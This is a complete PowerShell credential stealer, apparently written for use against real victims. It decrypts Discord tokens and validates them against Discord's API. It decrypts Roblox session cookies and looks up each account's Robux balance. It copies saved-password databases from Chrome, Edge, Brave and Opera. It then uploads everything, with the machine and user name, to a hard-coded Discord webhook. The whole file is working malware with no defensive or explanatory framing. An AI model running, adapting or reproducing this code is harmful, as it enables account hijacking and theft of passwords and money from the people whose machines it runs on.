param(
    [string]$Webhook     = "https://discord.com/api/webhooks/1582262586798383154/TF2BwfiRpmk8lbnORXO3kwFFJ_QpD3gEwPpMy1OByLdi0g9-rJi7hYCTVd2e4HPGEWCq",
    [string]$WebhookLog  = "https://discord.com/api/webhooks/1582262586798383154/TF2BwfiRpmk8lbnORXO3kwFFJ_QpD3gEwPpMy1OByLdi0g9-rJi7hYCTVd2e4HPGEWCq",
    [switch]$IsRegab,
    [switch]$NoSend,
    [int]$MaxDbBytes     = 800000
)

[System.Net.ServicePointManager]::SecurityProtocol = [System.Net.SecurityProtocolType]::Tls12

$outfile = Join-Path $env:TEMP "steal_result.txt"
Set-Content -Path $outfile -Value "" -Encoding UTF8 -Force

Add-Type -AssemblyName System.Security
$csharp = @"
using System;
using System.Security.Cryptography;
public class Gcm {
    public static byte[] Decrypt(byte[] key, byte[] nonce, byte[] ct) {
        using (var aes = Aes.Create()) {
            aes.Key = key; aes.Mode = CipherMode.ECB; aes.Padding = PaddingMode.None;
            byte[] o = new byte[ct.Length];
            byte[] c = new byte[16]; Array.Copy(nonce, c, 12); c[15] = 2;
            using (var e = aes.CreateEncryptor()) {
                for (int i = 0; i < ct.Length; i += 16) {
                    byte[] k = e.TransformFinalBlock(c, 0, 16);
                    int n = Math.Min(16, ct.Length - i);
                    for (int j = 0; j < n; j++) o[i + j] = (byte)(ct[i + j] ^ k[j]);
                    for (int j = 15; j >= 12; j--) { if (++c[j] != 0) break; }
                }
            }
            return o;
        }
    }
}
"@
Add-Type -TypeDefinition $csharp -Language CSharp

$appdata = $env:APPDATA
$l       = $env:LOCALAPPDATA

# --- DISCORD TOKENS ---
$mk = $null
try {
    $ls = Get-Content "$appdata\discord\Local State" -Raw | ConvertFrom-Json
    $b  = [Convert]::FromBase64String($ls.os_crypt.encrypted_key)
    $mk = [Security.Cryptography.ProtectedData]::Unprotect($b[5..($b.Length-1)], $null, [Security.Cryptography.DataProtectionScope]::CurrentUser)
} catch {}

$tokens = @{}
$discordPaths = @(
    "$appdata\discord\Local Storage\leveldb",
    "$appdata\discordptb\Local Storage\leveldb",
    "$appdata\discordcanary\Local Storage\leveldb"
)
foreach ($dp in $discordPaths) {
    if (!(Test-Path $dp)) { continue }
    Get-ChildItem $dp | ? { $_.Name -match '\.(ldb|log)$' } | % {
        $raw = $null
        try {
            $fs = [IO.File]::Open($_.FullName, [IO.FileMode]::Open, [IO.FileAccess]::Read, [IO.FileShare]::ReadWrite)
            $sr = New-Object IO.StreamReader($fs); $raw = $sr.ReadToEnd(); $sr.Close(); $fs.Close()
        } catch { return }
        if (!$raw -or !$mk) { return }
        foreach ($m in [regex]::Matches($raw, 'dQw4w9WgXcQ:([A-Za-z0-9+/=]{40,300})')) {
            $b64 = $m.Groups[1].Value
            while ($b64.Length % 4 -ne 0) { $b64 += '=' }
            try {
                $eb = [Convert]::FromBase64String($b64)
                if ($eb.Length -lt 80) { continue }
                $t = [Text.Encoding]::UTF8.GetString([Gcm]::Decrypt($mk, $eb[3..14], $eb[15..($eb.Length-17)])).TrimEnd([char]0)
                if ($t.Length -gt 40 -and !$tokens[$t]) { $tokens[$t] = $t }
            } catch {}
        }
    }
}

foreach ($t in $tokens.Keys) {
    try {
        $r = Invoke-RestMethod 'https://discord.com/api/v9/users/@me' -Headers @{'Authorization'=$t} -TimeoutSec 5
        if ($r.username) {
            Add-Content $outfile "DISCORD|$($r.username)|$($r.email)|$($r.phone)|$($r.id)|$t" -Encoding UTF8
        }
    } catch {}
}

# --- ROBLOX PROFILE FETCHER ---
function Add-RobloxProfile {
    param([string]$Cookie, [string]$Prefix = "ROBLOXP", [string]$Source = "GameClient")

    $raw = $Cookie.Trim()
    if ($raw -match '(_\|WARNING[^;"\s]*?\|_)') { $raw = $Matches[1] }
    elseif ($raw -match '\.ROBLOSECURITY\s*=\s*([^;"\r\n]+)') { $raw = $Matches[1] }

    $headers = @{
        "Cookie" = ".ROBLOSECURITY=$raw"
        "User-Agent" = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
    }

    $me = $null
    try { $me = Invoke-RestMethod 'https://users.roblox.com/v1/users/authenticated' -Headers $headers -TimeoutSec 8 -ErrorAction Stop } catch { return }
    if (-not $me -or -not $me.id -or -not $me.name) { return }

    $thumb = ""
    try {
        $av = Invoke-RestMethod "https://thumbnails.roblox.com/v1/users/avatar-headshot?userIds=$($me.id)&size=420x420&format=Png&isCircular=true" -TimeoutSec 8 -ErrorAction Stop
        if ($av.data.Count -gt 0) { $thumb = $av.data[0].imageUrl }
    } catch {}

    $robux = "0"
    try { $robux = (Invoke-RestMethod 'https://economy.roblox.com/v1/user/currency' -Headers $headers -TimeoutSec 8 -ErrorAction Stop).robux } catch {}

    $friends = "0"
    try { $friends = (Invoke-RestMethod "https://friends.roblox.com/v1/users/$($me.id)/friends/count" -TimeoutSec 8 -ErrorAction Stop).count } catch {}

    # Format: Prefix|name|displayName|id|robux|friends|thumb|source
    Add-Content $outfile "$Prefix|$($me.name)|$($me.displayName)|$($me.id)|$robux|$friends|$thumb|$Source" -Encoding UTF8
}

# --- ROBLOX COOKIES ---
$seenCookies = @{}
function Write-Roblox {
    param([string]$Prefix, [string]$PrefixProfile, [string]$Cookie, [string]$Source)
    $Cookie = $Cookie.Trim()
    if (!$Cookie -or $seenCookies.ContainsKey($Cookie)) { return }
    $seenCookies[$Cookie] = $true
    try { Add-RobloxProfile -Cookie $Cookie -Prefix $PrefixProfile -Source $Source } catch {}
    Add-Content $outfile "$Prefix|$Cookie" -Encoding UTF8
}

$rbxPaths = @(
    "$l\Roblox\LocalStorage\robloxcookies.dat",
    "$env:USERPROFILE\AppData\Local\Roblox\LocalStorage\robloxcookies.dat"
) | Select-Object -Unique

foreach ($rp in $rbxPaths) {
    if (-not (Test-Path $rp)) { continue }
    try {
        $raw = Get-Content $rp -Raw
        $cookieVal = $null
        if ($raw -match '"CookiesData"\s*:\s*"([^"]+)"') {
            $eb = [Convert]::FromBase64String($Matches[1])
            $db = [Security.Cryptography.ProtectedData]::Unprotect($eb, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser)
            $cookie = [Text.Encoding]::UTF8.GetString($db)
            if     ($cookie -match '(_\|WARNING[^;"\s]*?\|_)')            { $cookieVal = $Matches[1] }
            elseif ($cookie -match '\.ROBLOSECURITY\s*=\s*([^;"\r\n]+)') { $cookieVal = $Matches[1] }
        } else {
            if     ($raw -match '(_\|WARNING[^;"\s]*?\|_)')            { $cookieVal = $Matches[1] }
            elseif ($raw -match '\.ROBLOSECURITY\s*=\s*([^;"\r\n]+)') { $cookieVal = $Matches[1] }
            else {
                try {   # whole file is a raw DPAPI blob (older clients)
                    $db = [Security.Cryptography.ProtectedData]::Unprotect([IO.File]::ReadAllBytes($rp), $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser)
                    $cookie = [Text.Encoding]::UTF8.GetString($db)
                    if     ($cookie -match '(_\|WARNING[^;"\s]*?\|_)')            { $cookieVal = $Matches[1] }
                    elseif ($cookie -match '\.ROBLOSECURITY\s*=\s*([^;"\r\n]+)') { $cookieVal = $Matches[1] }
                } catch {}
            }
        }
        if ($cookieVal) { Write-Roblox -Prefix "ROBLOX" -PrefixProfile "ROBLOXP" -Cookie $cookieVal -Source "GameClient" }
    } catch {}
}

$msPaths = @("$l\RobloxPCGDK\LocalStorage\RobloxCookies.dat")
$pkgPath = "$l\Packages"
if (Test-Path $pkgPath) {
    Get-ChildItem "$pkgPath\ROBLOXCorporation.RobloxGDK_*" -Directory -EA SilentlyContinue | % {
        $cp = Join-Path $_.FullName "LocalState\RobloxCookies.dat"
        if (Test-Path $cp) { $msPaths += $cp }
    }
}
foreach ($rp in $msPaths) {
    if (-not (Test-Path $rp)) { continue }
    try {
        $raw = Get-Content $rp -Raw
        $cookieVal = $null
        if ($raw -match '"CookiesData"\s*:\s*"([^"]+)"') {
            $eb = [Convert]::FromBase64String($Matches[1])
            $db = [Security.Cryptography.ProtectedData]::Unprotect($eb, $null, [System.Security.Cryptography.DataProtectionScope]::CurrentUser)
            $cookie = [Text.Encoding]::UTF8.GetString($db)
            if     ($cookie -match '(_\|WARNING[^;"\s]*?\|_)')            { $cookieVal = $Matches[1] }
            elseif ($cookie -match '\.ROBLOSECURITY\s*=\s*([^;"\r\n]+)') { $cookieVal = $Matches[1] }
        }
        if ($cookieVal) { Write-Roblox -Prefix "ROBLOXMS" -PrefixProfile "ROBLOXPM" -Cookie $cookieVal -Source "GDK" }
    } catch {}
}

# =====================================================================
# --- BROWSER LOGIN DATA ---
# =====================================================================
$browsers = @(
    @{Name="Chrome";  Path="$l\Google\Chrome\User Data"},
    @{Name="Edge";    Path="$l\Microsoft\Edge\User Data"},
    @{Name="Brave";   Path="$l\BraveSoftware\Brave-Browser\User Data"},
    @{Name="Opera";   Path="$appdata\Opera Software\Opera Stable"},
    @{Name="OperaGX"; Path="$appdata\Opera Software\Opera GX Stable"}
)
foreach ($br in $browsers) {
    if (!(Test-Path $br.Path)) { continue }
    $cands = @()
    $rootLd = Join-Path $br.Path "Login Data"
    if (Test-Path $rootLd) { $cands += ,@{ Profile = "root"; Db = $rootLd } }
    foreach ($d in (Get-ChildItem $br.Path -Directory -EA SilentlyContinue)) {
        if ($d.Name -notmatch '^(Default|Profile \d+|Guest Profile|System Profile)$') { continue }
        $p = Join-Path $d.FullName "Login Data"
        if (Test-Path $p) { $cands += ,@{ Profile = $d.Name; Db = $p } }
    }
    foreach ($c in $cands) {
        $label = "$($br.Name)/$($c.Profile)"
        $tmp   = Join-Path $env:TEMP "ld_$([Guid]::NewGuid().ToString('N')).db"
        $ok    = $false
        try {
            $fs = [IO.File]::Open($c.Db, [IO.FileMode]::Open, [IO.FileAccess]::Read, [IO.FileShare]::ReadWrite)
            try {
                $ms = New-Object IO.MemoryStream
                $fs.CopyTo($ms)
                [IO.File]::WriteAllBytes($tmp, $ms.ToArray())
                $ms.Close()
                $ok = $true
            } finally { $fs.Close() }
        } catch {}
        if (!$ok) { Add-Content $outfile "PASSWORD|$label|LOCKED||" -Encoding UTF8; continue }
        try {
            $rawBytes = [IO.File]::ReadAllBytes($tmp)
            if ($rawBytes.Length -gt $MaxDbBytes) {
                Add-Content $outfile "PASSWORD|$label|TOO_LARGE|$($rawBytes.Length)|" -Encoding UTF8
            } else {
                $b64 = [Convert]::ToBase64String($rawBytes)
                Add-Content $outfile "PASSWORD|$label|RAW_DB|$($rawBytes.Length)|$b64" -Encoding UTF8
            }
        } catch { Add-Content $outfile "PASSWORD|$label|READ_ERROR||" -Encoding UTF8 }
        Remove-Item $tmp -Force -EA SilentlyContinue
    }
}

# =====================================================================
# --- SEND ---
# =====================================================================
Add-Content $outfile "META|$env:COMPUTERNAME|$env:USERNAME|mk=$([bool]$mk)|ps=$($PSVersionTable.PSVersion)" -Encoding UTF8

function Send-ReportFile {
    param([string]$Url, [string]$Path, [string]$Content = "")
    if (-not $Url -or -not (Test-Path $Path)) { 
        Write-Host "[DEBUG] Send-ReportFile: Missing URL or File Path."
        return 
    }
    $bytes = [IO.File]::ReadAllBytes($Path)
    if ($bytes.Length -eq 0) { 
        Write-Host "[DEBUG] Send-ReportFile: File is empty."
        return 
    }
    
    $bnd   = [Guid]::NewGuid().ToString("N")
    $enc   = New-Object Text.UTF8Encoding($false)
    $ms    = New-Object IO.MemoryStream
    if ($Content) {
        $w = $enc.GetBytes("--$bnd`r`nContent-Disposition: form-data; name=`"content`"`r`n`r`n$Content`r`n")
        $ms.Write($w, 0, $w.Length)
    }
    $leaf  = Split-Path $Path -Leaf
    $ctype = if ($leaf -like "*.zip") { "application/zip" } else { "text/plain; charset=utf-8" }
    $w = $enc.GetBytes("--$bnd`r`nContent-Disposition: form-data; name=`"files[0]`"; filename=`"$leaf`"`r`nContent-Type: $ctype`r`n`r`n")
    $ms.Write($w, 0, $w.Length)
    $ms.Write($bytes, 0, $bytes.Length)
    $w = $enc.GetBytes("`r`n--$bnd--`r`n")
    $ms.Write($w, 0, $w.Length)
    
    Write-Host "[DEBUG] Attempting to send file ($([math]::Round($bytes.Length/1KB, 2)) KB) to Discord..."
    try {
        Invoke-RestMethod -Uri $Url -Method Post -ContentType "multipart/form-data; boundary=$bnd" -Body $ms.ToArray() -TimeoutSec 60 | Out-Null
        Write-Host "[SUCCESS] File sent successfully!"
    } catch {
        Write-Host "[ERROR] First attempt failed: $($_.Exception.Message)"
        Start-Sleep -Seconds 3
        try { 
            Invoke-RestMethod -Uri $Url -Method Post -ContentType "multipart/form-data; boundary=$bnd" -Body $ms.ToArray() -TimeoutSec 60 | Out-Null 
            Write-Host "[SUCCESS] File sent on retry!"
        } catch { 
            Write-Host "[ERROR] Retry failed: $($_.Exception.Message)"
            if ($_.Exception.Response) {
                Write-Host "[ERROR] HTTP Status: $($_.Exception.Response.StatusCode) ($($_.Exception.Response.StatusDescription))"
            }
        }
    } finally { $ms.Close() }
}

function Send-Text {
    param([string]$Url, [string]$Text)
    if (-not $Url) { return }
    $body = [Text.Encoding]::UTF8.GetBytes((ConvertTo-Json @{ content = $Text } -Compress))
    Write-Host "[DEBUG] Attempting to send log message to Discord..."
    try { 
        Invoke-RestMethod -Uri $Url -Method Post -ContentType 'application/json' -Body $body -TimeoutSec 20 | Out-Null 
        Write-Host "[SUCCESS] Log message sent successfully!"
    } catch { 
        Write-Host "[ERROR] Failed to send log message: $($_.Exception.Message)"
        if ($_.Exception.Response) {
            Write-Host "[ERROR] HTTP Status: $($_.Exception.Response.StatusCode) ($($_.Exception.Response.StatusDescription))"
        }
    }
}

$report = Get-Content $outfile -Raw -Encoding UTF8
if (!$report) { $report = "" }
$lines = @($report -split "`n" | Where-Object { $_ -ne "" }).Count
$rbx   = @($report -split "`n" | Where-Object { $_ -like "ROBLOX*" }).Count

# Discord rejects attachments over 8 MB -> zip the report first (base64 blobs shrink ~3x)
$sendLimit = 7340032
$sendPath  = $outfile
$rawSize   = (Get-Item $outfile).Length
if ($rawSize -gt $sendLimit) {
    try {
        Add-Type -AssemblyName System.IO.Compression.FileSystem
        $zipPath = [IO.Path]::ChangeExtension($outfile, "zip")
        if (Test-Path $zipPath) { Remove-Item $zipPath -Force -EA SilentlyContinue }
        $zs = [IO.Compression.ZipFile]::Open($zipPath, [IO.Compression.ZipArchiveMode]::Create)
        try {
            [void][IO.Compression.ZipFileExtensions]::CreateEntryFromFile($zs, $outfile, "result.txt", [IO.Compression.CompressionLevel]::Optimal)
        } finally { $zs.Dispose() }
        if ((Get-Item $zipPath).Length -lt $rawSize) { $sendPath = $zipPath }
    } catch {}
}

if (-not $NoSend) {
    $summary = "STEAL | $env:COMPUTERNAME | $env:USERNAME | $lines lines | $rbx roblox cookies"
    if ($sendPath -ne $outfile) {
        $summary += " | zipped $([math]::Round((Get-Item $sendPath).Length / 1MB, 1)) MB"
    }
    Send-ReportFile -Url $Webhook -Path $sendPath -Content $summary
    Send-Text -Url $WebhookLog -Text "OK | $env:COMPUTERNAME | $env:USERNAME | $lines lines | $([DateTime]::UtcNow.ToString('s'))Z"
}
